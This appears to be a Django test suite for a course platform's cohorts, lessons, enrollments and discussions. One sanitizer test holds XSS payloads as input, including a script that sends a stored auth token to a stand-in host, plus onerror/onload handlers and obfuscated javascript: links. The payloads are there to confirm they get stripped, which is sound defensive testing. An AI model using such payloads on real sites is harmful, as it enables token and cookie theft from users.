from django.contrib.auth import get_user_model
from django.db import IntegrityError
from django.urls import reverse
from rest_framework import status
from rest_framework.test import APITestCase

from cohorts.models import Cohort, PricingPlan
from curriculum.admin import HTMLEmbedInlineForm
from curriculum.embed_sanitizer import sanitize_embed_html
from curriculum.models import (
    HTMLEmbed,
    Lesson,
    LessonPost,
    LessonReply,
    MCQ,
    Module,
    Notes,
    Video,
    VideoNote,
    Flashcard,
    GeneratedQuizQuestion,
)
from enrollments.models import Enrollment

User = get_user_model()


def create_sample_cohort(slug="algo-test-cohort"):
    return Cohort.objects.create(
        name="Algorithms Mastery",
        slug=slug,
        description="Comprehensive algorithms course",
        color="from-cyan-500 to-blue-500",
        image="https://example.com/algo.png",
        duration="8 weeks",
        level="Intermediate",
        start_date="2026-03-01",
        price=1000,
        original_price=2000,
        is_active=True,
    )


class CohortsModelAndViewsTests(APITestCase):
    def setUp(self):
        self.cohort = create_sample_cohort()
        self.user = User.objects.create_user(
            username="student-cohort@example.com",
            email="student-cohort@example.com",
            password="TestPassword123!",
        )

    def test_cohort_str_and_pricing_plan(self):
        self.assertEqual(str(self.cohort), "Algorithms Mastery")

        plan = PricingPlan.objects.create(
            cohort=self.cohort,
            plan_id="upfront",
            name="One-time Payment",
            price=1000,
            total=1180,
            description="Full lifetime access",
            display_order=1,
        )
        self.assertEqual(str(plan), "Algorithms Mastery - One-time Payment")

        # Duplicate plan_id per cohort raises IntegrityError
        with self.assertRaises(IntegrityError):
            PricingPlan.objects.create(
                cohort=self.cohort,
                plan_id="upfront",
                name="Duplicate Plan",
                price=1000,
                total=1180,
                description="Duplicate",
            )

    def test_cohorts_list_view(self):
        response = self.client.get(reverse("cohorts-list"))
        self.assertEqual(response.status_code, status.HTTP_200_OK)
        slugs = [c["slug"] for c in response.data["cohorts"]]
        self.assertIn(self.cohort.slug, slugs)

    def test_cohort_detail_view(self):
        response = self.client.get(reverse("cohort-detail", args=[self.cohort.slug]))
        self.assertEqual(response.status_code, status.HTTP_200_OK)
        self.assertEqual(response.data["cohort"]["name"], "Algorithms Mastery")

    def test_cohort_detail_not_found(self):
        response = self.client.get(reverse("cohort-detail", args=["non-existent-slug"]))
        self.assertEqual(response.status_code, status.HTTP_404_NOT_FOUND)


class CurriculumModelsAndViewsTests(APITestCase):
    def setUp(self):
        self.cohort = create_sample_cohort("curriculum-cohort")
        self.module = Module.objects.create(
            cohort=self.cohort,
            title="Module 1: Foundations",
            order=1,
            is_published=True,
        )
        self.lesson_preview = Lesson.objects.create(
            module=self.module,
            title="Lesson 1: Intro",
            order=1,
            lesson_type="video",
            is_published=True,
            is_free_preview=True,
        )
        self.lesson_locked = Lesson.objects.create(
            module=self.module,
            title="Lesson 2: Advanced",
            order=2,
            lesson_type="notes",
            is_published=True,
            is_free_preview=False,
        )
        self.user = User.objects.create_user(
            username="curr-student@example.com",
            email="curr-student@example.com",
            password="TestPassword123!",
        )

    def test_module_and_lesson_str(self):
        self.assertEqual(
            str(self.module),
            f"{self.cohort.name} — Module {self.module.order}: {self.module.title}",
        )
        self.assertEqual(
            str(self.lesson_preview),
            f"{self.module.title} — Lesson {self.lesson_preview.order}: {self.lesson_preview.title}",
        )

    def test_lesson_order_unique_within_module(self):
        with self.assertRaises(IntegrityError):
            Lesson.objects.create(
                module=self.module,
                title="Conflict",
                order=1,  # same order
                is_published=True,
            )

    def test_video_model_duration_display_and_url(self):
        video = Video.objects.create(
            lesson=self.lesson_preview,
            title="Intro Video",
            video_url="https://youtube.com/watch?v=123",
            duration_seconds=3665,
        )
        self.assertEqual(video.duration_display, "1:01:05")
        self.assertEqual(video.effective_video_url, "https://youtube.com/watch?v=123")
        self.assertEqual(str(video), "Video: Intro Video")

    def test_notes_model_file_size_display(self):
        notes = Notes.objects.create(
            lesson=self.lesson_locked,
            title="Cheat Sheet",
            file_url="https://example.com/sheet.pdf",
            file_type="pdf",
            file_size_bytes=2048 * 1024,  # 2MB
        )
        self.assertEqual(notes.file_size_display, "2.0 MB")
        self.assertEqual(notes.effective_file_url, "https://example.com/sheet.pdf")
        self.assertEqual(str(notes), "Notes: Cheat Sheet")

    def test_mcq_model(self):
        mcq = MCQ.objects.create(
            lesson=self.lesson_preview,
            question="What is O(1) complexity?",
            options=["Constant time", "Linear time", "Logarithmic time"],
            correct_answer=0,
            order=1,
        )
        self.assertEqual(mcq.correct_answer, 0)
        self.assertIn("What is O(1)", str(mcq))

    def test_html_embed_model(self):
        embed = HTMLEmbed.objects.create(
            lesson=self.lesson_preview,
            title="Demo",
            embed_html="<iframe></iframe>",
            order=1,
        )
        self.assertIn("Demo —", str(embed))

    def test_flashcard_model(self):
        fc = Flashcard.objects.create(
            user=self.user,
            lesson=self.lesson_preview,
            front="Binary Search time complexity?",
            back="O(log n)",
        )
        self.assertIn("Flashcard for", str(fc))

    def test_generated_quiz_question_unique_constraint(self):
        GeneratedQuizQuestion.objects.create(
            user=self.user,
            lesson=self.lesson_preview,
            question="Test question?",
            options=["A", "B"],
            correct_answer=0,
            explanation="Explanation",
            order=1,
        )
        with self.assertRaises(IntegrityError):
            GeneratedQuizQuestion.objects.create(
                user=self.user,
                lesson=self.lesson_preview,
                question="Duplicate order question",
                options=["A", "B"],
                correct_answer=0,
                explanation="Explanation",
                order=1,
            )

    def test_curriculum_detail_view_permissions(self):
        self.client.force_authenticate(user=self.user)
        res = self.client.get(reverse("curriculum-detail", args=[self.cohort.slug]))
        self.assertEqual(res.status_code, status.HTTP_200_OK)
        self.assertFalse(res.data["isEnrolled"])

        # After active enrollment:
        Enrollment.objects.create(
            user=self.user,
            cohort=self.cohort,
            amount=1000,
            status="active",
        )
        res_enrolled = self.client.get(reverse("curriculum-detail", args=[self.cohort.slug]))
        self.assertEqual(res_enrolled.status_code, status.HTTP_200_OK)
        self.assertTrue(res_enrolled.data["isEnrolled"])

    def test_lesson_detail_view_access(self):
        self.client.force_authenticate(user=self.user)

        # Free preview accessible without enrollment
        preview_res = self.client.get(
            reverse("lesson-detail", args=[self.cohort.slug, self.lesson_preview.id])
        )
        self.assertEqual(preview_res.status_code, status.HTTP_200_OK)

        # Locked lesson returns 403 for unenrolled user
        locked_res = self.client.get(
            reverse("lesson-detail", args=[self.cohort.slug, self.lesson_locked.id])
        )
        self.assertEqual(locked_res.status_code, status.HTTP_403_FORBIDDEN)

        # After enrollment, locked lesson becomes accessible
        Enrollment.objects.create(
            user=self.user,
            cohort=self.cohort,
            amount=1000,
            status="active",
        )
        unlocked_res = self.client.get(
            reverse("lesson-detail", args=[self.cohort.slug, self.lesson_locked.id])
        )
        self.assertEqual(unlocked_res.status_code, status.HTTP_200_OK)

    def test_lesson_notes_crud(self):
        self.client.force_authenticate(user=self.user)
        Enrollment.objects.create(
            user=self.user,
            cohort=self.cohort,
            amount=1000,
            status="active",
        )

        # Create video note
        create_res = self.client.post(
            reverse("lesson-notes", args=[self.cohort.slug, self.lesson_preview.id]),
            {"content": "Crucial point at 45 seconds", "timestamp": 45.0},
            format="json",
        )
        self.assertEqual(create_res.status_code, status.HTTP_201_CREATED)
        note_id = create_res.data["note"]["id"]

        # Fetch video notes
        fetch_res = self.client.get(
            reverse("lesson-notes", args=[self.cohort.slug, self.lesson_preview.id])
        )
        self.assertEqual(fetch_res.status_code, status.HTTP_200_OK)
        self.assertEqual(len(fetch_res.data["notes"]), 1)

        # Delete video note
        del_res = self.client.delete(
            reverse("delete-lesson-note", args=[self.cohort.slug, self.lesson_preview.id, note_id])
        )
        self.assertEqual(del_res.status_code, status.HTTP_204_NO_CONTENT)
        self.assertFalse(VideoNote.objects.filter(id=note_id).exists())

    def test_lesson_discussion_post_and_reply(self):
        self.client.force_authenticate(user=self.user)
        Enrollment.objects.create(
            user=self.user,
            cohort=self.cohort,
            amount=1000,
            status="active",
        )

        # Post discussion
        post_res = self.client.post(
            reverse("lesson-discussion", args=[self.cohort.slug, self.lesson_preview.id]),
            {"content": "How do we handle edge cases?"},
            format="json",
        )
        self.assertEqual(post_res.status_code, status.HTTP_201_CREATED)
        post_id = post_res.data["post"]["id"]

        # Reply to discussion
        reply_res = self.client.post(
            reverse("lesson-post-reply", args=[self.cohort.slug, self.lesson_preview.id, post_id]),
            {"content": "Check null pointer checks first."},
            format="json",
        )
        self.assertEqual(reply_res.status_code, status.HTTP_201_CREATED)

        # Upvote post
        upvote_res = self.client.post(
            reverse("upvote-lesson-post", args=[self.cohort.slug, self.lesson_preview.id, post_id])
        )
        self.assertEqual(upvote_res.status_code, status.HTTP_200_OK)
        self.assertTrue(upvote_res.data["upvoted"])

    def test_html_embed_sanitizes_malicious_payloads_on_save_and_read(self):
        # Legitimate iframe + static HTML is preserved safely.
        legit = HTMLEmbed.objects.create(
            lesson=self.lesson_preview,
            title="Loom Demo",
            embed_html=(
                '<div style="position: relative; padding-bottom: 56.25%; height: 0;">'
                '<iframe src="https://www.loom.com/embed/abc123" allowfullscreen '
                'style="position: absolute; top: 0; left: 0; width: 100%; height: 100%;"></iframe>'
                '</div>'
            ),
            order=1,
        )
        self.assertIn('src="https://www.loom.com/embed/abc123"', legit.embed_html)
        self.assertIn("allowfullscreen", legit.embed_html)

        # Malicious payloads are stripped on save.
        malicious = HTMLEmbed.objects.create(
            lesson=self.lesson_preview,
            title="Malicious",
            embed_html=(
                '<script>fetch("https://evil.test?t="+localStorage.getItem("auth_token"))</script>'
                '<svg onload="alert(document.cookie)"><script>alert(1)</script></svg>'
                '<img src="https://example.com/ok.png" onerror="alert(1)">'
                '<iframe src="javascript:alert(1)" srcdoc="<script>alert(1)</script>" '
                'sandbox="allow-same-origin allow-scripts" onload="alert(1)"></iframe>'
                '<a href="java&#x09;script:alert(1)" target="_blank">click</a>'
                '<div style="position: fixed; background: url(https://evil.test/bg.png)">hi</div>'
                '<div style="width: 100%; margin: u\\72l(https://evil.test/bg.png)">ok</div>'
                '<!-- sneaky comment -->'
            ),
            order=2,
        )
        self.assertNotIn("<script", malicious.embed_html.lower())
        self.assertNotIn("<svg", malicious.embed_html.lower())
        self.assertNotIn("onerror", malicious.embed_html.lower())
        self.assertNotIn("onload", malicious.embed_html.lower())
        self.assertNotIn("javascript:", malicious.embed_html.lower())
        self.assertNotIn("srcdoc", malicious.embed_html.lower())
        self.assertNotIn("allow-same-origin", malicious.embed_html.lower())
        self.assertNotIn("position: fixed", malicious.embed_html.lower())
        self.assertNotIn("url(", malicious.embed_html.lower())
        self.assertNotIn("\\72", malicious.embed_html.lower())
        self.assertNotIn("<!--", malicious.embed_html)
        self.assertIn('<img src="https://example.com/ok.png">', malicious.embed_html)

        # Simulate a legacy/direct-SQL unsanitized row and confirm API serializer sanitizes on read.
        HTMLEmbed.objects.filter(pk=malicious.pk).update(
            embed_html='<p>Safe</p><script>alert(document.cookie)</script><img src="https://example.com/a.png" onerror="alert(1)">'
        )
        self.client.force_authenticate(user=self.user)
        res = self.client.get(
            reverse("lesson-detail", args=[self.cohort.slug, self.lesson_preview.id])
        )
        self.assertEqual(res.status_code, status.HTTP_200_OK)
        embeds = {e["id"]: e["embedHtml"] for e in res.data["lesson"]["embeds"]}
        served = embeds[malicious.id]
        self.assertIn("<p>Safe</p>", served)
        self.assertNotIn("<script", served.lower())
        self.assertNotIn("onerror", served.lower())

    def test_html_embed_admin_form_rejects_pure_script_payload(self):
        form = HTMLEmbedInlineForm(
            data={
                "lesson": self.lesson_preview.id,
                "title": "Bad",
                "embed_html": "<script>alert(document.cookie)</script><style>body{display:none}</style>",
                "order": 1,
            }
        )
        self.assertFalse(form.is_valid())
        self.assertIn("embed_html", form.errors)

    def test_sanitize_embed_html_enforces_noopener_on_blank_links(self):
        out = sanitize_embed_html('<a href="https://example.com" target="_blank">Docs</a>')
        self.assertIn('rel="noopener noreferrer"', out)
